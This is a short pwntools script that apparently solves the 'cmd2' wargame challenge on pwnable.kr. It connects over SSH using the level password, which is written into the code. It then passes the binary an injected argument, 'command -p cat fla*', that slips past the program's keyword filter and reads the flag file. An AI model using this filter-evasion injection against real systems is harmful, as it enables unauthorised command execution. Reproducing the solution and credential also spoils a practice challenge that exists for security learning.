from pwn import *


def main():
    server = ssh(user="cmd2", host="pwnable.kr", port=2222,
                 password="mommy now I get what PATH environment is for :)")
    if not server.connected():
        return

    proc = server.process(
        argv=["./cmd2", "command -p cat fla*"], executable="./cmd2")
    lines = proc.recvall().strip().split(b"\n")
    flag = lines[-1]
    print(flag)

    server.close()


if __name__ == "__main__":
    main()
